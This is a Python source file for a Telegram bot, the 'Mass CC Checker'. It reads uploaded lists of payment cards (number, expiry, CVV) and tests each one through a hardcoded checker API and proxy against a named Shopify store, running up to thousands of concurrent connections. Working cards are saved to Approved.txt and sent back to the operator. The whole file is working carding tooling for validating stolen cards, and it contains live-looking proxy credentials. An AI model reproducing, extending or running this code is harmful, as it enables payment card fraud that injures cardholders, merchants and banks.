#!/usr/bin/env python3
"""
Mass Credit Card Checker – Async Telegram Bot
Commands:
  /mass          – reply with a .txt file of cards (one per line: number|mm|yy|cvv)
  /stop          – stop the current checking session
  /threads <N>   – set max concurrent HTTP connections (default 100, max 5000)
  /workers <N>   – set number of worker tasks (default 50, max 3000)
"""

import asyncio
import logging
import os
import time
from io import BytesIO
from typing import Optional

import aiofiles
import aiohttp
from telegram import Update, Document
from telegram.ext import Application, CommandHandler, MessageHandler, filters, ContextTypes

# ---------- configuration ----------
API_BASE = "http://62.72.20.10:8081/?"
SHOP_URL = "https://customsbyarrillc.myshopify.com"
PROXY_PARAM = "ca-mon.pvdata.host:8080:g2rTXpNfPdcw2fzGtWKp62yH:nizar1elad2"
REQUEST_TIMEOUT = aiohttp.ClientTimeout(total=30)   # 30 seconds
BOT_TOKEN = os.environ.get("BOT_TOKEN", "YOUR_BOT_TOKEN_HERE")

# global settings
MAX_THREADS = 5000
MAX_WORKERS = 3000
threads = 100          # current concurrency limit (semaphore)
workers = 50           # current worker tasks

# global state for a single running session
session_lock = asyncio.Lock()
current_session: Optional[asyncio.Task] = None
stop_event: Optional[asyncio.Event] = None
session_stats = {}     # shared dict updated by workers, read by dashboard

logging.basicConfig(level=logging.INFO, format="%(asctime)s - %(levelname)s - %(message)s")
logger = logging.getLogger(__name__)

# ---------- API call ----------
async def check_card(session: aiohttp.ClientSession, card: str, sem: asyncio.Semaphore) -> dict:
    """Hit the checker API. Returns dict with 'approved', 'card', 'error'."""
    url = f"{API_BASE}{card}&url={SHOP_URL}&proxy={PROXY_PARAM}"
    try:
        async with sem:   # obey global concurrency limit
            async with session.get(url, timeout=REQUEST_TIMEOUT) as resp:
                data = await resp.json()
    except Exception as e:
        logger.debug(f"Request error for {card}: {e}")
        return {"approved": False, "card": card, "error": str(e)}
    # parse response
    approved = data.get("Approved", "False") == "True"
    return {"approved": approved, "card": card, "error": None}

# ---------- file writing ----------
async def safe_append(filename: str, line: str):
    async with aiofiles.open(filename, "a") as f:
        await f.write(line + "\n")

# ---------- worker task ----------
async def worker(
    queue: asyncio.Queue,
    sem: asyncio.Semaphore,
    session: aiohttp.ClientSession,
    stats: dict,
    stop_ev: asyncio.Event,
    lock: asyncio.Lock,
):
    while not stop_ev.is_set():
        try:
            card = await asyncio.wait_for(queue.get(), timeout=0.5)
        except asyncio.TimeoutError:
            continue
        if card is None:   # sentinel to stop
            queue.task_done()
            break

        result = await check_card(session, card, sem)

        async with lock:
            stats["checked"] += 1
            if result["error"]:
                stats["errors"] += 1
            elif result["approved"]:
                stats["approved"] += 1
                await safe_append("Approved.txt", card)
            else:
                stats["declined"] += 1
                await safe_append("DECLINE.txt", card)

        queue.task_done()

# ---------- dashboard updater ----------
async def dashboard_updater(
    chat_id: int,
    message_id: int,
    app: Application,
    stats: dict,
    stop_ev: asyncio.Event,
    total: int,
    start_time: float,
):
    """Edit the progress message every 3 seconds."""
    while not stop_ev.is_set():
        await asyncio.sleep(3)
        checked = stats["checked"]
        elapsed = time.time() - start_time
        speed = checked / elapsed if elapsed > 0 else 0
        remaining = total - checked
        eta = (remaining / speed) if speed > 0 else float("inf")
        eta_str = f"{eta:.0f}s" if eta != float("inf") else "N/A"

        text = (
            f"📊 **Live Progress**\n"
            f"✅ Checked: {checked}/{total}\n"
            f"✔️ Approved: {stats['approved']}\n"
            f"❌ Declined: {stats['declined']}\n"
            f"⚠️ Errors: {stats['errors']}\n"
            f"⏱ Speed: {speed:.1f} cards/s\n"
            f"⏳ ETA: {eta_str}\n"
            f"⚙️ Threads: {threads} | Workers: {workers}"
        )
        try:
            await app.bot.edit_message_text(
                text, chat_id=chat_id, message_id=message_id, parse_mode="Markdown"
            )
        except Exception:
            pass  # message may be deleted or too old
    # final update when stopped
    checked = stats["checked"]
    elapsed = time.time() - start_time
    speed = checked / elapsed if elapsed > 0 else 0
    final_text = (
        f"🛑 **Session Finished**\n"
        f"Total: {total} | Checked: {checked}\n"
        f"✔️ Approved: {stats['approved']}\n"
        f"❌ Declined: {stats['declined']}\n"
        f"⚠️ Errors: {stats['errors']}\n"
        f"⏱ Speed: {speed:.1f} cards/s"
    )
    try:
        await app.bot.edit_message_text(
            final_text, chat_id=chat_id, message_id=message_id, parse_mode="Markdown"
        )
    except Exception:
        pass

# ---------- run session ----------
async def run_session(app: Application, chat_id: int, cards: list):
    global current_session, stop_event, session_stats

    # stop any existing session
    if current_session and not current_session.done():
        stop_event.set()
        await current_session
    stop_event = asyncio.Event()
    session_stats = {"checked": 0, "approved": 0, "declined": 0, "errors": 0}
    total = len(cards)

    # send initial progress message
    msg = await app.bot.send_message(chat_id, "⚡ Starting mass check...")
    message_id = msg.message_id

    # prepare async resources
    queue = asyncio.Queue()
    for card in cards:
        await queue.put(card.strip())
    # add sentinels for workers
    for _ in range(workers):
        await queue.put(None)

    sem = asyncio.Semaphore(threads)
    lock = asyncio.Lock()

    # start workers
    worker_tasks = []
    async with aiohttp.ClientSession() as session:
        for _ in range(workers):
            task = asyncio.create_task(
                worker(queue, sem, session, session_stats, stop_event, lock)
            )
            worker_tasks.append(task)

        # start dashboard updater
        start_time = time.time()
        dash_task = asyncio.create_task(
            dashboard_updater(chat_id, message_id, app, session_stats, stop_event, total, start_time)
        )

        # wait for stop event or queue exhaustion
        stop_task = asyncio.create_task(stop_event.wait())

        # also wait for all cards to be processed (queue joins)
        join_task = asyncio.create_task(queue.join())

        # whichever finishes first: stop signal or all done
        done, pending = await asyncio.wait(
            [stop_task, join_task], return_when=asyncio.FIRST_COMPLETED
        )

        # if stop was requested before finishing, we cancel workers
        if stop_event.is_set():
            # workers will see the sentinel and exit, but we need to drain queue
            # drain remaining queue by cancelling workers and clearing queue
            for t in worker_tasks:
                t.cancel()
            # abort join_task
            join_task.cancel()
        else:
            # all cards processed naturally; set stop_event to stop dashboard
            stop_event.set()

        # wait for dashboard to finish
        await dash_task

    # upload result files
    for filename in ["Approved.txt", "DECLINE.txt"]:
        try:
            async with aiofiles.open(filename, "rb") as f:
                content = await f.read()
            if content:
                await app.bot.send_document(
                    chat_id, document=BytesIO(content), filename=filename
                )
        except FileNotFoundError:
            pass

    logger.info("Session completed.")

# ---------- Telegram command handlers ----------
async def cmd_mass(update: Update, context: ContextTypes.DEFAULT_TYPE):
    """Handle /mass command – must be a reply to a .txt file."""
    if not update.message.reply_to_message or not update.message.reply_to_message.document:
        await update.message.reply_text(
            "Please **reply** to a message containing a `.txt` file with cards (one per line).",
            parse_mode="Markdown",
        )
        return

    doc: Document = update.message.reply_to_message.document
    if not doc.file_name.endswith(".txt"):
        await update.message.reply_text("Only `.txt` files are accepted.")
        return

    await update.message.reply_text("📥 Downloading file...")
    file = await doc.get_file()
    file_bytes = await file.download_as_bytearray()
    content = file_bytes.decode("utf-8")
    cards = [line.strip() for line in content.splitlines() if line.strip()]

    if not cards:
        await update.message.reply_text("File is empty.")
        return

    await update.message.reply_text(f"🚀 Starting check of {len(cards)} cards...")
    # run in background; we don't await so that bot stays responsive
    asyncio.create_task(run_session(context.application, update.effective_chat.id, cards))

async def cmd_stop(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global stop_event
    if stop_event and not stop_event.is_set():
        stop_event.set()
        await update.message.reply_text("⏹️ Stop signal sent. Finishing current batch...")
    else:
        await update.message.reply_text("No active checking session.")

async def cmd_threads(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global threads
    try:
        val = int(context.args[0])
    except (IndexError, ValueError):
        await update.message.reply_text(f"Usage: /threads <1-{MAX_THREADS}>\nCurrent: {threads}")
        return
    if 1 <= val <= MAX_THREADS:
        threads = val
        await update.message.reply_text(f"✅ Max concurrent connections set to {threads}.")
    else:
        await update.message.reply_text(f"Value must be between 1 and {MAX_THREADS}.")

async def cmd_workers(update: Update, context: ContextTypes.DEFAULT_TYPE):
    global workers
    try:
        val = int(context.args[0])
    except (IndexError, ValueError):
        await update.message.reply_text(f"Usage: /workers <1-{MAX_WORKERS}>\nCurrent: {workers}")
        return
    if 1 <= val <= MAX_WORKERS:
        workers = val
        await update.message.reply_text(f"✅ Workers set to {workers}.")
    else:
        await update.message.reply_text(f"Value must be between 1 and {MAX_WORKERS}.")

async def start(update: Update, context: ContextTypes.DEFAULT_TYPE):
    await update.message.reply_text(
        "👋 **Mass CC Checker Bot**\n"
        "Commands:\n"
        "/mass – reply to a .txt file with cards\n"
        "/stop – stop current session\n"
        "/threads N – set concurrency (max 5000)\n"
        "/workers N – set worker count (max 3000)\n\n"
        "Default: threads=100, workers=50",
        parse_mode="Markdown",
    )

# ---------- main ----------
def main():
    app = Application.builder().token(BOT_TOKEN).build()
    app.add_handler(CommandHandler("start", start))
    app.add_handler(CommandHandler("mass", cmd_mass))
    app.add_handler(CommandHandler("stop", cmd_stop))
    app.add_handler(CommandHandler("threads", cmd_threads))
    app.add_handler(CommandHandler("workers", cmd_workers))

    logger.info("Bot started. Press Ctrl+C to stop.")
    app.run_polling()

if __name__ == "__main__":
    main()
